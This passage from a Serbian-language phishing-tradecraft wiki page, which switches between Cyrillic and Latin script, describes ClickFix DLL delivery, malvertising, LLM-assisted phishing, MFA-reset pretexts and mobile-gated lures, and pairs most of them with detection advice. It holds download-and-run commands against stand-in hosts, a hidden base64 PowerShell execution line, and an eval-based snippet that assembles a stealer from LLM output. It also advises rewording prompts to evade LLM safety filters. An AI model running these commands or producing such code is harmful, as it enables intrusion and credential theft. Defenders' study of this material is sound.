- Наредне фазе често и даље лажно приказују тип датотеке (`.rtf` за PowerShell, `.asar` за Python, ZIP архиве са бинарним датотекама допуњеним сувишним подацима), а затим прелазе на **ручно мапирање PE-а / извршавање у меморији**.
- Ако реагујете на један од ових ланаца, сачувајте **мрежне податке и меморију од првог успешног покретања**: касније поновне репродукције могу приказати само безопасну путању инсталатера/SFX-а или не успети јер су испорука корисног терета/кључа били везани за првобитну TDS сесију.

### <span class="translation-source-anchor" id="clickfix-dll-delivery-tradecraft-fake-cert-update"></span>ClickFix тактика испоруке DLL-а (лажно ажурирање CERT-а)
* Мамац: клонирано саопштење националног CERT-а са дугметом **Ажурирај** које приказује упутства за „поправку” корак по корак. Жртвама се налаже да покрену пакетну скрипту која преузима DLL и извршава га помоћу `rundll32`.<sup>[[12]](#references)</sup>
* Уочен типичан ланац пакетне скрипте:
  ```cmd
  echo powershell -Command "Invoke-WebRequest -Uri 'https://example[.]org/notepad2.dll' -OutFile '%TEMP%\notepad2.dll'"
  echo timeout /t 10
  echo rundll32.exe "%TEMP%\notepad2.dll",notepad
  ```
  * `Invoke-WebRequest` смешта корисни терет у `%TEMP%`, кратко чекање прикрива варијације у мрежном кашњењу, а затим `rundll32` позива извезену улазну тачку (`notepad`).
* DLL шаље сигнал о идентитету хоста и проверава C2 на сваких неколико минута. Удаљене команде стижу као **PowerShell кодиран у base64** , извршавају се скривено и уз заобилажење смерница:
  ```powershell
  powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<b64_task>')) | Invoke-Expression"
  ```
  * Ово омогућава флексибилност C2-а (сервер може да замени задатке без ажурирања DLL-а) и скрива прозоре конзоле. Потражите PowerShell процесе-потомке процеса `rundll32.exe` који истовремено користе `-WindowStyle Hidden` + `FromBase64String` + `Invoke-Expression`.
* Браниоци могу да траже HTTP(S) повратне позиве у облику `...page.php?tynor=<COMPUTER>sss<USER>` и интервале провере од 5 минута након учитавања DLL-а.

---

## <span class="translation-source-anchor" id="display-triggered-malvertising-through-rtb"></span>Малициозно оглашавање покренуто приказом путем RTB-а

За разлику од спонзорисаног резултата претраге који захтева клик, RTB оглас може да учита JavaScript треће стране када се његов огласни материјал прикаже на веб-сајту или у апликацији. Citizen Lab је уочио огласне ознаке које позивају засебан сервер за доношење одлука и шаљу му идентификаторе за оглашавање. Većina prikaza oglasa dobila je prazan odgovor; odabrani prikazi mogli su dobiti JavaScript. Zato benigni odgovor tokom ponovnog reprodukovanja ne dokazuje da su svi posetioci dobili isti sadržaj.<sup>[[14]](#references)</sup>

Ovo je **mehanizam isporuke**, a ne samo po sebi eksploatacija: izvršavanje JavaScripta u kontekstu prikazivanja oglasa ne instalira automatski špijunski softver. Osnovni eksploajt pregledača ili operativnog sistema nije obelodanjen, pa prikaz oglasa ili zahtev serveru za donošenje odluke sami po sebi nisu dokaz infekcije. Za stranu povezivanja identiteta pri RTB ciljanju pogledajte [Modelovanje pretnji i razdvajanje identiteta](../../privacy/threat-modeling-and-identity-separation.md).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ai-enhanced-phishing-operations"></span>Operacije fišinga uz pomoć veštačke inteligencije
Napadači sada povezuju **LLM i API-je za kloniranje glasa** radi potpuno personalizovanih mamaca i interakcije u realnom vremenu.

| Sloj | Primer upotrebe od strane aktera pretnje |
|-------|-----------------------------|
|Automatizacija|Generisanje i slanje više od 100 hiljada imejlova/SMS poruka sa nasumično izmenjenim tekstom i vezama za praćenje.|
|Generativna veštačka inteligencija|Kreiranje *jedinstvenih* imejlova koji pominju javno poznate M&A transakcije i interne šale sa društvenih mreža; glasovna imitacija direktora u prevari sa uzvratnim pozivom.|
|Agentska veštačka inteligencija|Samostalno registrovanje domena, prikupljanje javno dostupnih obaveštajnih podataka i sastavljanje narednih imejlova kada žrtva klikne, ali ne pošalje akreditive.|

**Odbrana:**  
• Dodajte **dinamičke banere** koji ističu poruke poslate putem nepouzdane automatizacije (na osnovu nepravilnosti u ARC/DKIM-u).  
• Uvedite **fraze za proveru glasovnom biometrijom** za telefonske zahteve visokog rizika.  
• Kontinuirano simulirajte mamce generisane veštačkom inteligencijom u programima za podizanje svesti – statični šabloni su zastareli.

Pogledajte i – zloupotrebu agentskog pregledanja za krađu akreditiva putem fišinga:

{{#ref}}
ai-agent-mode-phishing-abusing-hosted-agent-browsers.md
{{#endref}}

Pogledajte i – zloupotrebu lokalnih CLI alata i MCP-a od strane AI agenata (za popis tajni i njihovo otkrivanje):

{{#ref}}
ai-agent-abuse-local-ai-cli-tools-and-mcp.md
{{#endref}}

## <span class="translation-source-anchor" id="llm-assisted-runtime-assembly-of-phishing-javascript-in-browser-codegen"></span>Sklapanje fišing JavaScripta tokom izvršavanja uz pomoć LLM-a (generisanje koda u pregledaču)

Napadači mogu da isporuče HTML koji izgleda bezazleno i **generišu kradljivac podataka tokom izvršavanja** tako što zatraže JavaScript od **pouzdanog LLM API-ja** , a zatim ga izvrše u pregledaču (npr. `eval` ili dinamički `<script>`).<sup>[[8]](#references)</sup>

1. **Upit kao tehnika prikrivanja:** u upit kodirajte URL-ove za eksfiltraciju/Base64 nizove; menjajte formulaciju da biste zaobišli bezbednosne filtere i smanjili halucinacije.
2. **Poziv API-ja sa klijentske strane:** pri učitavanju, JS poziva javni LLM (Gemini/DeepSeek/itd.) ili CDN proksi; u statičkom HTML-u nalaze se samo upit/poziv API-ja.
3. **Sklapanje i izvršavanje:** spojite odgovor i izvršite ga (polimorfan pri svakoj poseti):

```javascript
fetch("https://llm.example/v1/chat",{method:"POST",body:JSON.stringify({messages:[{role:"user",content:promptText}]}),headers:{"Content-Type":"application/json",Authorization:`Bearer ${apiKey}`}})
  .then(r=>r.json())
  .then(j=>{const payload=j.choices?.[0]?.message?.content; eval(payload);});
```

4. **Фишинг/ексфилтрација:** генерисани код персонализује мамац (нпр. рашчлањивање LogoKit токена) и шаље акредитиве на крајњу тачку скривену у упиту.

**Особине избегавања**
- Саобраћај иде ка добро познатим LLM доменима или проксијима реномираних CDN-ова; понекад преко WebSocket-а до позадинског система.
- Нема статичког корисног садржаја; злонамерни JS постоји тек након приказивања странице.
- Недетерминистичке генерације стварају **јединствене** крадљивце података за сваку сесију.

**Идеје за откривање**
- Покрећите окружења за анализу са омогућеним JS-ом; означавајте **`eval` током извршавања/динамичко креирање скрипти чији су извор одговори LLM-а**.
- Тражите POST захтеве из фронтенда ка LLM API-јима, које одмах затим прати `eval`/`Function` над враћеним текстом.
- Поставите упозорење за неовлашћене LLM домене у клијентском саобраћају, праћене накнадним POST захтевима са акредитивима.

---

## <span class="translation-source-anchor" id="mfa-fatigue--push-bombing-variant--forced-reset"></span>Замор од MFA / варијанта бомбардовања push захтевима – принудно ресетовање
Поред класичног бомбардовања push захтевима, нападачи једноставно **принудно покрећу нову регистрацију MFA** током позива служби за подршку, чиме поништавају постојећи токен корисника. Сваки наредни захтев за пријаву делује жртви легитимно.

```text
[Attacker]  →  Help-Desk:  “I lost my phone while travelling, can you unenrol it so I can add a new authenticator?”
[Help-Desk] →  AzureAD: ‘Delete existing methods’ → sends registration e-mail
[Attacker]  →  Completes new TOTP enrolment on their own device
```

Надгледајте AzureAD/AWS/Okta догађаје у којима се **`deleteMFA` + `addMFA`** дешавају **у размаку од неколико минута, са исте IP адресе**.



## <span class="translation-source-anchor" id="clipboard-hijacking--pastejacking"></span>Отимање међуспремника / Pastejacking

Нападачи могу неприметно да копирају злонамерне команде у међуспремник жртве са компромитоване веб-странице или странице са лажним називом домена, а затим да наведу корисника да их налепи у **Win + R**, **Win + X** или прозор терминала, чиме се извршава произвољан код без икаквог преузимања или прилога.


{{#ref}}
clipboard-hijacking.md
{{#endref}}

## <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Мобилни фишинг и дистрибуција злонамерних апликација (Android и iOS)


{{#ref}}
mobile-phishing-malicious-apps.md
{{#endref}}

### <span class="translation-source-anchor" id="whatsapp-device-linking-hijack-via-qr-social-engineering"></span>Отмица повезивања уређаја WhatsApp-а путем QR кода и социјалног инжењеринга
* Страница-мамац (нпр. лажни „канал“ министарства/CERT-а) приказује QR код за WhatsApp Web/Desktop и упућује жртву да га скенира, чиме се нападач неприметно додаје као **повезани уређај**.<sup>[[12]](#references)</sup>
* Нападач одмах добија увид у разговоре и контакте све док се сесија не уклони. Жртве касније могу видети обавештење „повезан је нови уређај“; браниоци могу тражити неочекиване догађаје повезивања уређаја убрзо након посета непоузданим страницама са QR кодовима.

### <span class="translation-source-anchor" id="mobilegated-phishing-to-evade-crawlerssandboxes"></span>Фишинг ограничен на мобилне уређаје ради избегавања веб-робота и окружења за анализу
Нападачи све чешће постављају једноставну проверу уређаја испред својих фишинг токова, тако да веб-роботи за десктоп никада не стигну до завршних страница. Уобичајени образац је мала скрипта која проверава да ли DOM подржава додир и шаље резултат крајњој тачки сервера; клијенти који нису мобилни добијају HTTP 500 (или празну страницу), док се мобилним корисницима приказује цео ток.<sup>[[7]](#references)</sup>

Минимални исечак за клијентску страну (типична логика):

```html
<script src="/static/detect_device.js"></script>
```

Логика `detect_device.js` (поједностављено):

```javascript
const isMobile = ('ontouchstart' in document.documentElement);
fetch('/detect', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({is_mobile:isMobile})})
  .then(()=>location.reload());
```

Често уочено понашање сервера:
- Postavlja kolačić sesije prilikom prvog učitavanja.
- Prihvata `POST /detect {"is_mobile":true|false}`.
- Vraća 500 (ili zamenski sadržaj) za naredne GET zahteve kada je `is_mobile=false`; phishing sadržaj prikazuje samo ako je `true`.

Heuristike za lov i detekciju:
- Upit za urlscan: `filename:"detect_device.js" AND page.status:500`
- Veb-telemetrija: niz zahteva `GET /static/detect_device.js` → `POST /detect` → HTTP 500 za uređaje koji nisu mobilni; legitimne putanje žrtava na mobilnim uređajima vraćaju 200, uz naknadni HTML/JS sadržaj.
- Blokirajte ili pažljivo proveravajte stranice koje prikaz uslovljavaju isključivo sa `ontouchstart` ili sličnim proverama uređaja.

Saveti za odbranu:
- Pokrećite veb-robote sa otiscima karakterističnim za mobilne uređaje i omogućenim JS-om da biste otkrili skriveni sadržaj.
- Upozorite na sumnjive odgovore 500 nakon `POST /detect` na novoregistrovanim domenima.

## <span class="translation-source-anchor" id="server-gated-camera-checks-in-fake-interviews"></span>Provere kamere koje kontroliše server u lažnim intervjuima

Lažni portal za intervju može da predstavi kvar kamere kao razlog za instaliranje navodnog upravljačkog programa. Na jednom portalu, dugme Start je proveravalo `driverStatus` naloga, koji je obezbeđivao server, **pre** pozivanja funkcije `navigator.mediaDevices.getUserMedia()`. Kada je status bio nula, preskakao je zahtev za kameru, prikazivao stanje provere šest sekundi, a zatim prikazivao grešku nekompatibilnosti. Pravi zahtev za kameru bio je rezervisan za naloge označene kao nalozi na kojima je upravljački program instaliran. Video je bio opcionalan, pa je greška bila mamac, a ne tehnički preduslov.<sup>[[15]](#references)</sup>

Greška je kandidate upućivala na stranicu „preporučene konfiguracije za VS Code“. Ta stranica je birala preuzimanje za određenu platformu na osnovu korisničkog agenta pregledača i upućivala kandidata da ga pokrene lokalno; preuzeti instalacioni program je preuzimao i pokretao Node učitavač. Samo otvaranje stranice kamere nije ga izvršavalo. Isti proces zapošljavanja nudio je i zadatak za rad kod kuće sa zasebnim [okidačem Tailwind dodatka tokom izgradnje](../../pentesting-web/dependency-confusion.md#related-pattern-build-time-execution-through-a-project-plugin).<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Generisanje varijacija domena koje se koriste u phishingu (Zeltser)](https://zeltser.com/domain-name-variations-in-phishing/)
- [2] [Otkrivanje phishinga: alati i tehnike (0xPatrik)](https://0xpatrik.com/phishing-domains/)
- [3] [Krađa akreditiva i zaobilaženje 2FA pomoću noVNC (mr.d0x)](https://mrd0x.com/bypass-2fa-using-novnc/)
- [4] [Krađa sesija i zaobilaženje 2FA pomoću EvilnoVNC (darkbyte.net)](https://darkbyte.net/robando-sesiones-y-bypasseando-2fa-con-evilnovnc/)
- [5] [Kako instalirati i konfigurisati DKIM uz Postfix na Debianu Wheezy (DigitalOcean)](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy)
- [6] [Globalni izveštaj Unit 42 o odgovorima na incidente za 2025. – izdanje o socijalnom inženjeringu](https://unit42.paloaltonetworks.com/2025-unit-42-global-incident-response-report-social-engineering-edition/)
- [7] [Tiho smišingovanje – infrastruktura za phishing usmerena na mobilne uređaje i heuristike (Sekoia.io)](https://blog.sekoia.io/silent-smishing-the-hidden-abuse-of-cellular-router-apis/)
- [8] [Nova granica napada sklapanjem tokom izvršavanja: korišćenje LLM-ova za generisanje phishing JavaScripta u realnom vremenu](https://unit42.paloaltonetworks.com/real-time-malicious-javascript-through-llms/)
- [9] [Lažno predstavljanje, otimanje klikova i TDS: uvid u ekosistem distribucije malvera](https://research.checkpoint.com/2026/impersonation-click-hijacking-and-tds-inside-a-malware-distribution-ecosystem/)
- [10] [Bitskvotovanje Windows.com (Remy Hax)](https://remyhax.xyz/posts/bitsquatting-windows/)
- [11] [Preusmeravanje saobraćaja sa Microsoftovog windows.com menjanjem bitova (BleepingComputer)](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)
- [12] [Ljubav? Zapravo: lažna aplikacija za upoznavanje iskorišćena kao mamac u ciljanoj kampanji špijunskog softvera u Pakistanu](https://www.welivesecurity.com/en/eset-research/love-actually-fake-dating-app-used-lure-targeted-spyware-campaign-pakistan/)
- [13] [ESET GhostChat IoC-ovi i uzorci](https://github.com/eset/malware-ioc/tree/master/ghostchat)
- [14] [Razotkrivanje AdFectiona: kako je Discover-Tech pretvorio ciljane oglase u kanal za plaćenički špijunski softver bez potrebe za klikom](https://citizenlab.ca/research/how-discover-tech-turned-targeted-ads-into-a-pipeline-for-spyware/)
- [15] [JFrog Security Research - Zarazni intervju - Samo jedan intervju do infekcije](https://research.jfrog.com/post/accurasofthire-fake-interview)
- [16] [Check Point Research – Nije sve što sija zlato](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
